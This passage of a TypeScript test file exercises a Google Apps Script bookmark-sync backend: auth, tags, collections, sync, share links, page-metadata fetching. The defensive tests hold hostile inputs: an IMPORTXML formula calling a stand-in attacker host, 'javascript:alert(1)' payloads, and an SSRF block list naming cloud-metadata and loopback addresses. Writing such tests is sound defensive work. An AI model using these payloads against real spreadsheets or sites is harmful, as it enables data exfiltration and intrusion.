import assert from "node:assert/strict";
import { test } from "node:test";
import { COMMON_COLUMNS, TABLES } from "../../../packages/schema/src/index.ts";
import { createEnv, registry, type Env } from "./fake-gas.ts";

const EMAIL = "owner@example.com";

function ready(): Env & { user: { id: string; email: string }; call: (action: string, params?: unknown) => any } {
  const env = createEnv();
  env.props.set("ALLOWED_EMAIL", EMAIL);
  env.props.set("OAUTH_CLIENT_ID", "client-123");
  env.ctx.setupDatabase_(env.ss);
  const user = env.ctx.userFromEmail_(EMAIL);
  const call = (action: string, params?: unknown) => JSON.parse(JSON.stringify(env.ctx.run_(user, action, params)));
  return { ...env, user, call };
}

const plain = (v: unknown) => JSON.parse(JSON.stringify(v));
const url = (path: string) => ({ original_url: `https://example.com/${path}?utm_source=x`, normalized_url: `https://example.com/${path}` });
const code = (fn: () => unknown) => { try { fn(); } catch (e: any) { return e.code; } return null; };

test("GAS のテーブル定義が packages/schema と一致する", () => {
  const env = createEnv();
  const gas = plain(env.ctx.TABLE_COLUMNS) as Record<string, string[]>;
  assert.deepEqual(Object.keys(gas).sort(), Object.keys(TABLES).sort());
  for (const [name, t] of Object.entries(TABLES)) {
    assert.deepEqual([...gas[name]!, ...plain(env.ctx.COMMON_COLUMNS)], [...t.columns], name);
  }
  assert.deepEqual(plain(env.ctx.COMMON_COLUMNS), [...COMMON_COLUMNS]);
});

test("セットアップは全シートを作り、何度実行しても安全", () => {
  const env = ready();
  const names = env.ss.sheets.map((s) => s.name).sort();
  assert.deepEqual(names, [...Object.keys(TABLES), "_meta", "curation"].sort());
  assert.equal(env.ss.getSheetByName("シート1"), null);
  env.call("items.create", url("a"));
  const again = plain(env.ctx.setupDatabase_(env.ss));
  assert.deepEqual(again.created, []);
  assert.equal(env.call("sync.pull", { since: 0 }).tables.items.length, 1);
});

test("不足している列はセットアップで追加される", () => {
  const env = ready();
  const sheet = env.ss.getSheetByName("items")!;
  const idx = (sheet.data[0] as string[]).indexOf("summary");
  for (const row of sheet.data) row.splice(idx, 1);
  assert.equal(code(() => env.call("sync.pull", {})), "SCHEMA");
  env.ctx.setupDatabase_(env.ss);
  assert.ok((sheet.data[0] as string[]).includes("summary"));
  assert.equal(env.call("ping").ok, true);
});

test("URL登録で item・capture・job が作られ、シートに保存される", () => {
  const env = ready();
  const res = env.call("items.create", { ...url("post"), title: "Hello", tags: ["Design", "design ", "Web"] });
  assert.equal(res.duplicate, false);
  assert.equal(res.item.domain, "example.com");
  assert.equal(res.item.capture_status, "pending");
  assert.equal(res.job.trigger, "new");
  const pulled = env.call("sync.pull", { since: 0 });
  assert.equal(pulled.tables.items.length, 1);
  assert.equal(pulled.tables.captures.length, 1);
  assert.equal(pulled.tables.capture_jobs.length, 1);
  assert.deepEqual(pulled.tables.tags.map((t: any) => t.name).sort(), ["Design", "Web"]);
  assert.equal(pulled.tables.item_tags.length, 2);
  assert.equal(pulled.rev, pulled.cursor);
});

test("同じURLの再登録は新しいスナップショットになり、過去分を上書きしない", () => {
  const env = ready();
  const first = env.call("items.create", url("same"));
  const second = env.call("items.create", url("same"));
  assert.equal(second.duplicate, true);
  assert.equal(second.item.id, first.item.id);
  assert.notEqual(second.capture.id, first.capture.id);
  assert.equal(second.job.trigger, "recapture");
  const pulled = env.call("sync.pull", {});
  assert.equal(pulled.tables.items.length, 1);
  assert.equal(pulled.tables.captures.length, 2);
  assert.equal(env.call("items.create", { ...url("same"), recapture: false }).duplicate, true);
  assert.equal(env.call("sync.pull", {}).tables.captures.length, 2);
});

test("不正なURLは拒否する", () => {
  const env = ready();
  assert.equal(code(() => env.call("items.create", { original_url: "javascript:alert(1)", normalized_url: "javascript:alert(1)" })), "INVALID_URL");
  assert.equal(code(() => env.call("items.create", { original_url: "https://a.example/", normalized_url: "" })), "INVALID_URL");
});

test("更新は version が一致するときだけ通り、不一致は CONFLICT", () => {
  const env = ready();
  const { item } = env.call("items.create", url("v"));
  const updated = env.call("items.update", { id: item.id, version: item.version, patch: { user_note: "memo", is_favorite: true, url_hash: "x" } }).item;
  assert.equal(updated.user_note, "memo");
  assert.equal(updated.is_favorite, "true");
  assert.equal(updated.url_hash, item.url_hash);
  assert.equal(Number(updated.version), Number(item.version) + 1);
  assert.equal(code(() => env.call("items.update", { id: item.id, version: item.version, patch: { user_note: "old" } })), "CONFLICT");
  assert.equal(code(() => env.call("items.update", { id: item.id, patch: { user_note: "no version" } })), "CONFLICT");
});

test("数式として解釈され得る値は文字列のまま往復する", () => {
  const env = ready();
  const titles = ['=IMPORTXML("https://evil.example","//a")', "+1 (555)", "-dash", "@mention", "'quoted"];
  titles.forEach((title, i) => env.call("items.create", { ...url(`f${i}`), title }));
  const stored = env.call("sync.pull", {}).tables.items.map((r: any) => r.title);
  assert.deepEqual(stored.sort(), [...titles].sort());
});

test("タグの付け替え: 大文字小文字を同一視し、外したタグは論理削除、戻すと復活", () => {
  const env = ready();
  const { item } = env.call("items.create", url("t"));
  assert.deepEqual(env.call("items.setTags", { id: item.id, tags: ["Typography", " web  design "] }).tags, ["Typography", "web design"]);
  assert.deepEqual(env.call("items.setTags", { id: item.id, tags: ["typography"] }).tags, ["Typography"]);
  let pulled = env.call("sync.pull", {});
  assert.equal(pulled.tables.tags.length, 2);
  assert.equal(pulled.tables.item_tags.filter((l: any) => l.deleted_at === "").length, 1);
  env.call("items.setTags", { id: item.id, tags: ["Typography", "Web Design"] });
  pulled = env.call("sync.pull", {});
  assert.equal(pulled.tables.item_tags.length, 2);
  assert.equal(pulled.tables.item_tags.filter((l: any) => l.deleted_at === "").length, 2);
});

test("タグの統合と改名", () => {
  const env = ready();
  const a = env.call("items.create", { ...url("m1"), tags: ["typo"] }).item;
  const b = env.call("items.create", { ...url("m2"), tags: ["typo", "typography"] }).item;
  const tags = env.call("sync.pull", {}).tables.tags;
  const typo = tags.find((t: any) => t.name === "typo");
  const typography = tags.find((t: any) => t.name === "typography");
  assert.equal(code(() => env.call("tags.update", { id: typo.id, version: typo.version, patch: { name: "Typography" } })), "DUPLICATE");
  assert.equal(env.call("tags.merge", { from_id: typo.id, to_id: typography.id }).moved, 2);
  const pulled = env.call("sync.pull", {});
  const live = pulled.tables.item_tags.filter((l: any) => l.deleted_at === "");
  assert.deepEqual(live.map((l: any) => [l.item_id, l.tag_id]).sort(), [[a.id, typography.id], [b.id, typography.id]].sort());
  assert.notEqual(pulled.tables.tags.find((t: any) => t.id === typo.id).deleted_at, "");
});

test("コレクション: 同じアイテムを複数に所属させ、並べ替え・削除できる", () => {
  const env = ready();
  const items = ["c1", "c2", "c3"].map((p) => env.call("items.create", url(p)).item);
  const c1 = env.call("collections.create", { name: "Architecture" }).collection;
  const c2 = env.call("collections.create", { name: "Ideas" }).collection;
  assert.equal(env.call("collections.addItems", { collection_id: c1.id, item_ids: items.map((i) => i.id) }).added, 3);
  assert.equal(env.call("collections.addItems", { collection_id: c2.id, item_ids: [items[0].id] }).added, 1);
  assert.equal(env.call("collections.addItems", { collection_id: c1.id, item_ids: [items[0].id] }).added, 0);
  env.call("collections.reorder", { collection_id: c1.id, item_ids: [items[2].id, items[0].id] });
  let links = env.call("sync.pull", {}).tables.collection_items.filter((l: any) => l.collection_id === c1.id && l.deleted_at === "");
  links.sort((x: any, y: any) => Number(x.sort_order) - Number(y.sort_order));
  assert.deepEqual(links.map((l: any) => l.item_id), [items[2].id, items[0].id, items[1].id]);
  assert.equal(env.call("collections.removeItems", { collection_id: c1.id, item_ids: [items[1].id] }).removed, 1);
  env.call("collections.delete", { id: c2.id });
  links = env.call("sync.pull", {}).tables.collection_items.filter((l: any) => l.deleted_at === "");
  assert.equal(links.length, 2);
});

test("差分同期: since 以降だけを返し、ページ分割できる", () => {
  const env = ready();
  for (let i = 0; i < 5; i++) env.call("items.create", url(`s${i}`));
  const all = env.call("sync.pull", { since: 0 });
  const first = env.call("sync.pull", { since: 0, limit: 4 });
  assert.equal(first.more, true);
  let count = 4;
  let cursor = first.cursor;
  for (let guard = 0; guard < 20; guard++) {
    const page = env.call("sync.pull", { since: cursor, limit: 4 });
    count += Object.values(page.tables as Record<string, unknown[]>).reduce((n, rows) => n + rows.length, 0);
    cursor = page.cursor;
    if (!page.more) break;
  }
  assert.equal(count, 15);
  assert.equal(cursor, all.rev);
  assert.deepEqual(env.call("sync.pull", { since: all.rev }).tables, {});
  const { item } = env.call("items.create", url("s-new"));
  const delta = env.call("sync.pull", { since: all.rev });
  assert.deepEqual(delta.tables.items.map((r: any) => r.id), [item.id]);
});

test("削除は論理削除で、復元できる。他の利用者の行は見えない", () => {
  const env = ready();
  const { item } = env.call("items.create", url("d"));
  env.call("items.delete", { id: item.id });
  assert.notEqual(env.call("sync.pull", {}).tables.items[0].deleted_at, "");
  assert.equal(code(() => env.call("items.update", { id: item.id, version: "2", patch: {} })), "NOT_FOUND");
  assert.equal(env.call("items.restore", { id: item.id }).item.deleted_at, "");

  const other = { id: "u_other", email: "other@example.com" };
  assert.deepEqual(plain(env.ctx.run_(other, "sync.pull", {})).tables, {});
  assert.equal(code(() => env.ctx.run_(other, "items.update", { id: item.id, version: "3", patch: {} })), "NOT_FOUND");
  assert.equal(code(() => env.ctx.run_(other, "items.setTags", { id: item.id, tags: ["x"] })), "NOT_FOUND");
});

test("許可されていないメールアドレスは拒否する", () => {
  const env = ready();
  assert.equal(code(() => env.ctx.userFromEmail_("someone@example.com")), "FORBIDDEN");
  assert.equal(code(() => env.ctx.userFromEmail_("")), "FORBIDDEN");
  env.props.delete("ALLOWED_EMAIL");
  assert.equal(code(() => env.ctx.userFromEmail_(EMAIL)), "FORBIDDEN");
});

test("IDトークン検証: 発行先・期限・メールを確認し、結果をキャッシュする", () => {
  const env = ready();
  const exp = String(Math.floor(Date.now() / 1000) + 3600);
  const good = { iss: "https://accounts.google.com", aud: "client-123", email: EMAIL, email_verified: "true", exp };
  env.tokens.set("good", { code: 200, body: good });
  env.tokens.set("wrong-aud", { code: 200, body: { ...good, aud: "other-client" } });
  env.tokens.set("expired", { code: 200, body: { ...good, exp: "1" } });
  env.tokens.set("unverified", { code: 200, body: { ...good, email_verified: "false" } });
  env.tokens.set("stranger", { code: 200, body: { ...good, email: "stranger@example.com" } });
  assert.equal(env.ctx.verifyIdToken_("good").email, EMAIL);
  assert.equal(env.ctx.verifyIdToken_("good").email, EMAIL);
  assert.equal(env.fetchCount.n, 1);
  for (const t of ["wrong-aud", "expired", "unverified", "bogus", ""]) assert.equal(code(() => env.ctx.verifyIdToken_(t)), "UNAUTHENTICATED", t);
  assert.equal(code(() => env.ctx.verifyIdToken_("stranger")), "FORBIDDEN");
});

test("doPost: トークンなしは拒否、正しいトークンで実行できる", () => {
  const env = ready();
  const exp = String(Math.floor(Date.now() / 1000) + 3600);
  env.tokens.set("good", { code: 200, body: { iss: "accounts.google.com", aud: "client-123", email: EMAIL, email_verified: "true", exp } });
  const post = (body: unknown) => JSON.parse(env.ctx.doPost({ postData: { contents: typeof body === "string" ? body : JSON.stringify(body) } }).text);
  assert.equal(post({ action: "ping" }).error.code, "UNAUTHENTICATED");
  assert.equal(post("not json").error.code, "INVALID");
  assert.equal(post({ id_token: "good", action: "nope" }).error.code, "UNKNOWN_ACTION");
  const created = post({ id_token: "good", action: "items.create", params: url("post") });
  assert.equal(created.ok, true);
  assert.equal(post({ id_token: "good", action: "sync.pull", params: {} }).data.tables.items.length, 1);
});

test("セッション: Google ログインの後に端末用の長いログイン情報を発行し、期限内は Google を使わずに通る", () => {
  const env = ready();
  const exp = String(Math.floor(Date.now() / 1000) + 3600);
  env.tokens.set("good", { code: 200, body: { iss: "accounts.google.com", aud: "client-123", email: EMAIL, email_verified: "true", exp } });
  const post = (body: unknown) => JSON.parse(env.ctx.doPost({ postData: { contents: JSON.stringify(body) } }).text);
  const made = post({ id_token: "good", action: "session.create" });
  assert.equal(made.ok, true);
  const session = made.data.session_token as string;
  assert.ok(session.startsWith("s1."));
  assert.equal(post({ id_token: session, action: "sync.pull", params: {} }).ok, true);
  assert.equal(env.fetchCount.n, 1); // 2回目以降は Google に問い合わせない
  assert.equal(env.props.get("sess:" + env.ctx.sha256Hex_(session)) !== undefined, true);
  assert.equal(post({ id_token: "s1.unknown", action: "ping" }).error.code, "UNAUTHENTICATED");
});

test("セッション: 期限切れは拒否し、使うと期限が延びる。許可外のメールになったら通らない", () => {
  const env = ready();
  const now = Math.floor(Date.now() / 1000);
  const session = "s1.test-session";
  const key = "sess:" + env.ctx.sha256Hex_(session);
  env.props.set(key, JSON.stringify({ email: EMAIL, exp: now - 10, last: now - 100 }));
  assert.equal(code(() => env.ctx.verifyIdToken_(session)), "UNAUTHENTICATED");
  env.props.set(key, JSON.stringify({ email: EMAIL, exp: now + 3600, last: now - 2 * 86400 }));
  assert.equal(env.ctx.verifyIdToken_(session).email, EMAIL);
  const rec = JSON.parse(env.props.get(key) as string);
  assert.ok(rec.exp > now + 50 * 86400, "期限が60日後まで延びる");
  env.props.set(key, JSON.stringify({ email: "stranger@example.com", exp: now + 3600, last: now }));
  assert.equal(code(() => env.ctx.verifyIdToken_(session)), "FORBIDDEN");
});

test("共有リンク: すべて・コレクションのリンクを作り、ログインなしで閲覧でき、無効にできる", () => {
  const env = ready();
  const items = ["s1", "s2", "s3"].map((p) => env.call("items.create", { ...url(p), user_note: "メモ " + p }).item);
  env.call("items.setTags", { id: items[0].id, tags: ["Architecture"] });
  const col = env.call("collections.create", { name: "見せたいもの" }).collection;
  env.call("collections.addItems", { collection_id: col.id, item_ids: [items[2].id, items[0].id] });
  const post = (body: unknown) => JSON.parse(env.ctx.doPost({ postData: { contents: JSON.stringify(body) } }).text);

  const all = env.call("share.create", { scope: "all" });
  assert.match(all.token, /^sh_[0-9a-f]{40}$/);
  assert.equal(env.call("share.create", { scope: "all" }).token, all.token, "同じ範囲は同じリンク");
  const one = env.call("share.create", { scope: "collection", collection_id: col.id });
  assert.notEqual(one.token, all.token);
  assert.equal(env.call("share.list", {}).length, 2);

  const viewAll = post({ action: "share.view", params: { token: all.token } });
  assert.equal(viewAll.ok, true);
  assert.equal(viewAll.data.items.length, 3);
  const first = viewAll.data.items.find((i: any) => i.id === items[0].id);
  assert.deepEqual(first.tags, ["Architecture"]);
  assert.equal(first.user_note, "メモ s1");
  assert.equal(first.user_id, undefined, "利用者の情報は返さない");

  const viewOne = post({ action: "share.view", params: { token: one.token } });
  assert.equal(viewOne.data.title, "見せたいもの");
  assert.deepEqual(viewOne.data.items.map((i: any) => i.id), [items[2].id, items[0].id]);

  env.call("items.delete", { id: items[2].id });
  assert.equal(post({ action: "share.view", params: { token: one.token } }).data.items.length, 1, "削除したアイテムは出ない");

  env.call("share.revoke", { token: one.token });
  assert.equal(post({ action: "share.view", params: { token: one.token } }).error.code, "NOT_FOUND");
  assert.equal(post({ action: "share.view", params: { token: "sh_" + "0".repeat(40) } }).error.code, "NOT_FOUND");
  assert.equal(post({ action: "share.list" }).error.code, "UNAUTHENTICATED", "管理はログインが必要");

  const again = env.call("share.create", { scope: "collection", collection_id: col.id });
  env.call("collections.delete", { id: col.id });
  assert.equal(post({ action: "share.view", params: { token: again.token } }).error.code, "NOT_FOUND", "削除したコレクションのリンクは無効");
  assert.equal(code(() => env.call("share.create", { scope: "everything" })), "INVALID");
});

test("複数の利用者: 管理者が追加した人だけ使え、データは利用者ごとに分かれ、外すと使えなくなる", () => {
  const env = ready();
  const FRIEND = "friend@example.com";
  const as = (email: string) => (action: string, params?: unknown) =>
    JSON.parse(JSON.stringify(env.ctx.run_(env.ctx.userFromEmail_(email), action, params)));
  assert.equal(code(() => env.ctx.userFromEmail_(FRIEND)), "FORBIDDEN");
  assert.equal(code(() => env.call("users.add", { email: "not-an-email" })), "INVALID");
  const list = env.call("users.add", { email: " Friend@Example.com " });
  assert.deepEqual(list.map((u: any) => [u.email, u.owner]), [[EMAIL, true], [FRIEND, false]]);

  const friend = as(FRIEND);
  assert.equal(code(() => friend("users.list")), "FORBIDDEN", "管理者以外は利用者を管理できない");
  env.call("items.create", url("mine"));
  const theirs = friend("items.create", url("mine")).item;
  assert.equal(theirs.created !== false, true, "同じURLでも別の人なら別のアイテム");
  friend("items.setTags", { id: theirs.id, tags: ["Friend"] });
  assert.equal(env.call("sync.pull", { since: 0 }).tables.items.length, 1);
  assert.equal(friend("sync.pull", { since: 0 }).tables.items.length, 1);
  assert.equal((env.call("sync.pull", { since: 0 }).tables.tags ?? []).length, 0, "他の人のタグは見えない");
  assert.equal(code(() => env.call("items.update", { id: theirs.id, expected_version: theirs.version, title: "x" })), "NOT_FOUND");

  const link = friend("share.create", { scope: "all" });
  const post = (body: unknown) => JSON.parse(env.ctx.doPost({ postData: { contents: JSON.stringify(body) } }).text);
  assert.equal(post({ action: "share.view", params: { token: link.token } }).data.items.length, 1);

  assert.equal(code(() => env.call("users.remove", { email: EMAIL })), "INVALID", "管理者自身は外せない");
  env.call("users.remove", { email: FRIEND });
  assert.equal(code(() => env.ctx.userFromEmail_(FRIEND)), "FORBIDDEN");
  assert.equal(post({ action: "share.view", params: { token: link.token } }).error.code, "NOT_FOUND", "外した人の共有リンクは無効");
});

test("複数の利用者: ALLOWED_EMAIL はカンマや空白で区切って書ける", () => {
  const env = ready();
  env.props.set("ALLOWED_EMAIL", `${EMAIL}, a@example.com\nB@example.com,,`);
  assert.equal(env.ctx.userFromEmail_("b@example.com").isOwner, false);
  assert.equal(env.ctx.userFromEmail_(EMAIL).isOwner, true);
  assert.equal(env.ctx.usersList_(env.ctx.userFromEmail_(EMAIL)).length, 3);
});

test("api: Apps Script API 経由では実行者のメールで判定する", () => {
  const env = ready();
  assert.equal(plain(env.ctx.api({ action: "ping" })).ok, true);
  env.activeEmail.value = "intruder@example.com";
  assert.equal(plain(env.ctx.api({ action: "ping" })).error.code, "FORBIDDEN");
});

test("整理シート: 書き出し、チェックした行だけ反映する", () => {
  const env = ready();
  const a = env.call("items.create", { ...url("k1"), title: "A", tags: ["old"] }).item;
  const b = env.call("items.create", { ...url("k2"), title: "B" }).item;
  assert.equal(plain(env.ctx.curationRefresh_(env.ctx.database_(), env.user)).count, 2);
  const sheet = env.ss.getSheetByName("curation")!;
  const header = sheet.data[0] as string[];
  const col = (name: string) => header.indexOf(name);
  const rowOf = (id: string) => sheet.data.find((r) => r[col("item_id")] === id)!;
  assert.equal(rowOf(a.id)[col("tags")], "old");
  rowOf(a.id)[col("new_tags")] = "architecture、 Library ,architecture";
  rowOf(a.id)[col("summary")] = "要約";
  rowOf(a.id)[col("apply")] = true;
  rowOf(b.id)[col("new_tags")] = "ignored";

  const preview = plain(env.ctx.curationApply_(env.ctx.database_(), env.user, true));
  assert.deepEqual([preview.rows, preview.tagChanges, preview.summaryChanges, preview.noteChanges], [1, 1, 1, 0]);
  assert.equal(env.call("sync.pull", {}).tables.tags.length, 1);

  const before = env.call("sync.pull", {}).rev;
  env.ctx.menuCurationApply();
  const delta = env.call("sync.pull", { since: before });
  assert.equal(delta.tables.items[0].summary, "要約");
  assert.deepEqual(delta.tables.tags.map((t: any) => t.name).sort(), ["Library", "architecture"]);
  const all = env.call("sync.pull", {});
  const liveA = all.tables.item_tags.filter((l: any) => l.item_id === a.id && l.deleted_at === "");
  assert.equal(liveA.length, 2);
  assert.equal(all.tables.item_tags.filter((l: any) => l.item_id === b.id).length, 0);
  assert.equal(rowOf(a.id)[col("apply")], false);
});

const PAGE = `<!doctype html><html lang="ja"><head>
<meta charset="utf-8"><title>Fallback &amp; Title</title>
<meta property="og:title" content="展示空間の動線設計 &quot;ノート&quot;">
<meta name="description" content="会場構成の考え方をまとめた記事。">
<meta property="og:image" content="/img/cover.jpg">
<meta property="og:type" content="article">
<meta property="article:published_time" content="2026-05-01T09:00:00+09:00">
<link rel="shortcut icon" href="favicon.png">
<script>var x = "<meta property='og:title' content='ignored'>";</script>
</head><body><nav>メニュー ホーム</nav><main><h1>見出し</h1><p>本文の一段落目です。${"あ".repeat(300)}</p><script>alert(1)</script></main><footer>フッター</footer></body></html>`;

test("メタデータ抽出: OGP・相対URL・抜粋・文字参照", () => {
  const env = createEnv();
  const m = plain(env.ctx.parseMeta_(PAGE, "https://example.com/blog/post"));
  assert.equal(m.title, '展示空間の動線設計 "ノート"');
  assert.equal(m.description, "会場構成の考え方をまとめた記事。");
  assert.equal(m.image_url, "https://example.com/img/cover.jpg");
  assert.equal(m.favicon_url, "https://example.com/blog/favicon.png");
  assert.equal(m.content_type, "article");
  assert.equal(m.lang, "ja");
  assert.equal(m.published_at, "2026-05-01T00:00:00.000Z");
  assert.ok(m.excerpt.startsWith("見出し 本文の一段落目です。"));
  assert.ok(!m.excerpt.includes("メニュー") && !m.excerpt.includes("alert") && !m.excerpt.includes("フッター"));
  assert.ok(m.excerpt.length <= 1000);
  const bare = plain(env.ctx.parseMeta_("<html><head><title> Only  title </title></head><body>hello</body></html>", "https://a.example/x/y"));
  assert.deepEqual([bare.title, bare.image_url, bare.favicon_url, bare.content_type, bare.excerpt], ["Only title", "", "https://a.example/favicon.ico", "page", "hello"]);
  assert.equal(plain(env.ctx.parseMeta_('<meta property="og:image" content="javascript:alert(1)">', "https://a.example/")).image_url, "");
});

test("内部向けの宛先は取得しない", () => {
  const env = createEnv();
  for (const h of ["localhost", "127.0.0.1", "10.1.2.3", "169.254.169.254", "192.168.0.1", "172.20.0.1", "[::1]", "intranet", "db.internal", "0x7f.0.0.1", "2130706433", ""]) {
    assert.equal(env.ctx.isBlockedHost_(h), true, h);
  }
  for (const h of ["example.com", "8.8.8.8", "www.loc.gov", "172.32.0.1"]) assert.equal(env.ctx.isBlockedHost_(h), false, h);
  assert.equal(plain(env.ctx.fetchPageMeta_("http://169.254.169.254/latest")).error_code, "SSRF_BLOCKED");
  env.pages.set("https://example.com/r", { code: 302, headers: { Location: "http://localhost/admin" } });
  assert.equal(plain(env.ctx.fetchPageMeta_("https://example.com/r")).error_code, "SSRF_BLOCKED");
});

test("items.fetchMeta: 取得結果を item・capture・job に反映する", () => {
  const env = ready();
  env.pages.set("https://example.com/post?utm_source=x", { code: 301, headers: { Location: "/blog/post" } });
  env.pages.set("https://example.com/blog/post", { code: 200, body: PAGE });
  const { item } = env.call("items.create", url("post"));
  const res = env.call("items.fetchMeta", { id: item.id });
  assert.equal(res.ok, true);
  assert.equal(res.item.title, '展示空間の動線設計 "ノート"');
  assert.equal(res.item.image_url, "https://example.com/img/cover.jpg");
  assert.equal(res.item.capture_status, "completed");
  assert.equal(res.item.content_type, "article");
  const all = env.call("sync.pull", {});
  assert.equal(all.tables.captures[0].archive_status, "completed");
  assert.equal(all.tables.captures[0].page_url, "https://example.com/blog/post");
  assert.equal(all.tables.capture_jobs[0].status, "completed");
  assert.equal(res.item.latest_capture_id, all.tables.captures[0].id);
});

test("items.fetchMeta: YouTube は oEmbed のタイトルと、黒帯のないサムネイルを保存する（ページの関係ない画像は使わない）", () => {
  const env = ready();
  const watch = "https://www.youtube.com/watch?v=abcdefghijk";
  env.pages.set(watch, { code: 200, body: '<html><head><title>YouTube</title><meta property="og:title" content="YouTube"><meta property="og:image" content="https://www.youtube.com/img/unrelated.png"></head><body></body></html>' });
  env.pages.set("https://www.youtube.com/oembed?format=json&url=" + encodeURIComponent(watch), {
    code: 200, body: JSON.stringify({ title: "動画のタイトル", thumbnail_url: "https://i.ytimg.com/vi/abcdefghijk/hqdefault.jpg" }),
  });
  env.pages.set("https://i.ytimg.com/vi/abcdefghijk/maxresdefault.jpg", { code: 404 });
  env.pages.set("https://i.ytimg.com/vi/abcdefghijk/hq720.jpg", { code: 200, headers: { "Content-Type": "image/jpeg" } });
  const { item } = env.call("items.create", { original_url: watch, normalized_url: watch });
  const res = env.call("items.fetchMeta", { id: item.id });
  assert.equal(res.item.title, "動画のタイトル");
  assert.equal(res.item.image_url, "https://i.ytimg.com/vi/abcdefghijk/hq720.jpg");
  assert.equal(res.item.content_type, "video");
});

test("items.fetchMeta: YouTube のページを取得できなくても、短縮URL・Shorts からタイトルとサムネイルを取る", () => {
  const env = ready();
  const short = "https://youtu.be/abcdefghijk";
  env.pages.set(short, { code: 403 });
  env.pages.set("https://www.youtube.com/oembed?format=json&url=" + encodeURIComponent(short), { code: 200, body: JSON.stringify({ title: "短縮URLの動画" }) });
  const { item } = env.call("items.create", { original_url: short, normalized_url: short });
  const res = env.call("items.fetchMeta", { id: item.id });
  assert.equal(res.item.capture_status, "completed");
  assert.equal(res.item.title, "短縮URLの動画");
  assert.equal(res.item.image_url, "https://i.ytimg.com/vi/abcdefghijk/mqdefault.jpg");
  assert.equal(env.ctx.youtubeId_("https://www.youtube.com/shorts/abcdefghijk?feature=share"), "abcdefghijk");
  assert.equal(env.ctx.youtubeId_("https://www.youtube.com/@channel"), "");
});

test("items.fetchMeta: ボット対策で取得できなくても、ブラウザで読んだタイトル・画像・説明を使う", () => {
  const env = ready();
  env.pages.set("https://example.com/kid?utm_source=x", { code: 403 });
  const { item } = env.call("items.create", {
    ...url("kid"), title: "ページの名前", image_url: "https://img.example.com/og.jpg", description: "ブラウザで読んだ説明",
  });
  const res = env.call("items.fetchMeta", { id: item.id, browser_meta: true });
  assert.deepEqual(
    [res.ok, res.error_code, res.item.capture_status, res.item.title, res.item.image_url, res.item.description],
    [false, "BLOCKED_ROBOTS", "completed", "ページの名前", "https://img.example.com/og.jpg", "ブラウザで読んだ説明"],
  );
  const bad = env.call("items.create", { ...url("bad"), image_url: "javascript:alert(1)" }).item;
  assert.equal(bad.image_url, "");
});

test("items.fetchMeta: 手入力したタイトルは上書きしない。失敗は理由を記録し、再取得できる", () => {
  const env = ready();
  env.pages.set("https://example.com/a?utm_source=x", { code: 403 });
  const { item } = env.call("items.create", { ...url("a"), title: "自分で付けた名前" });
  let res = env.call("items.fetchMeta", { id: item.id });
  assert.deepEqual([res.ok, res.error_code, res.item.capture_status, res.item.title], [false, "BLOCKED_ROBOTS", "failed", "自分で付けた名前"]);
  env.pages.set("https://example.com/a?utm_source=x", { code: 200, body: PAGE });
  env.call("items.refetch", { id: item.id });
  res = env.call("items.fetchMeta", { id: item.id });
  assert.deepEqual([res.ok, res.item.capture_status, res.item.title], [true, "completed", "自分で付けた名前"]);
  assert.equal(res.item.description, "会場構成の考え方をまとめた記事。");
  const captures = env.call("sync.pull", {}).tables.captures;
  assert.deepEqual(captures.map((c: any) => c.archive_status).sort(), ["completed", "failed"]);

  env.pages.set("https://example.com/b?utm_source=x", { code: 200, throws: "Request timed out" });
  const b = env.call("items.create", url("b")).item;
  assert.equal(env.call("items.fetchMeta", { id: b.id }).error_code, "TIMEOUT");
  env.pages.set("https://example.com/c?utm_source=x", { code: 200, headers: { "Content-Type": "application/pdf" } });
  const c = env.call("items.create", url("c")).item;
  assert.equal(env.call("items.fetchMeta", { id: c.id }).item.content_type, "pdf");
});

test("初期セットアップはメニュー用トリガーを1つだけ登録する", () => {
  const env = createEnv();
  env.ctx.menuSetup();
  env.ctx.menuSetup();
  assert.deepEqual(env.triggers, ["cabinetMenu", "dailyMaintenance"]);
  assert.equal(env.props.get("ALLOWED_EMAIL"), "owner@example.com");
  assert.equal(env.menus.n, 2);
});

test("setup は画面を出せない状況でも完了する", () => {
  const env = createEnv();
  env.ctx.uiAvailable = false;
  assert.match(env.ctx.setup(), /作成したシート/);
  env.ctx.menuSetup();
  assert.deepEqual(env.triggers, ["cabinetMenu", "dailyMaintenance"]);
  assert.ok(env.ss.getSheetByName("items"));
  assert.equal(env.alerts.length, 0);
});

test("代表画像の指定がないページは本文の最初の画像を使う", () => {
  const env = createEnv();
  const html = `<html><head><title>図</title></head><body>
    <img src="img/spacer.gif"><img src="data:image/gif;base64,AAAA"><img src="logo.png"><img src="bullet.gif" width="12" height="12">
    <img src="zo_kame_hebi.jpg" width="600" height="450" alt="図"><img src="second.jpg"></body></html>`;
  assert.equal(plain(env.ctx.parseMeta_(html, "https://a.example/cosmo/fig/page.html")).image_url, "https://a.example/cosmo/fig/zo_kame_hebi.jpg");
  const withOg = `<head><meta property="og:image" content="https://cdn.example/og.png"></head><body><img src="x.jpg"></body>`;
  assert.equal(plain(env.ctx.parseMeta_(withOg, "https://a.example/")).image_url, "https://cdn.example/og.png");
  assert.equal(plain(env.ctx.parseMeta_("<body><img src='icon.png'></body>", "https://a.example/")).image_url, "");
  const ads = `<body><img src="https://tpc.googlesyndication.com/x/ad.jpg" width="300" height="250"><img src="/banners/campaign.jpg"><img data-src="/photos/main.jpg" src="data:image/gif;base64,AA"></body>`;
  assert.equal(plain(env.ctx.parseMeta_(ads, "https://a.example/")).image_url, "https://a.example/photos/main.jpg");
});

test("端末で採番したIDで登録できる。不正・重複は拒否する", () => {
  const env = ready();
  const id = "0b9d4c0e-6f0a-4f2b-9a53-1c2d3e4f5a6b";
  assert.equal(env.call("items.create", { ...url("cid"), id }).item.id, id);
  assert.equal(code(() => env.call("items.create", { ...url("cid2"), id })), "DUPLICATE");
  assert.equal(code(() => env.call("items.create", { ...url("cid3"), id: "=1+1" })), "INVALID");
});

test("items.setTags は端末が取り込める行を返す。コレクションも同様", () => {
  const env = ready();
  const { item } = env.call("items.create", url("rows"));
  const res = env.call("items.setTags", { id: item.id, tags: ["A", "b"] });
  assert.deepEqual(res.tags, ["A", "b"]);
  assert.deepEqual(res.rows.tags.map((t: any) => t.name).sort(), ["A", "b"]);
  assert.equal(res.rows.item_tags.filter((l: any) => l.deleted_at === "").length, 2);
  const cid = "1b9d4c0e-6f0a-4f2b-9a53-1c2d3e4f5a6b";
  assert.equal(env.call("collections.create", { id: cid, name: "Ideas" }).collection.id, cid);
  const added = env.call("collections.addItems", { collection_id: cid, item_ids: [item.id] });
  assert.equal(added.links.length, 1);
  const removed = env.call("collections.removeItems", { collection_id: cid, item_ids: [item.id] });
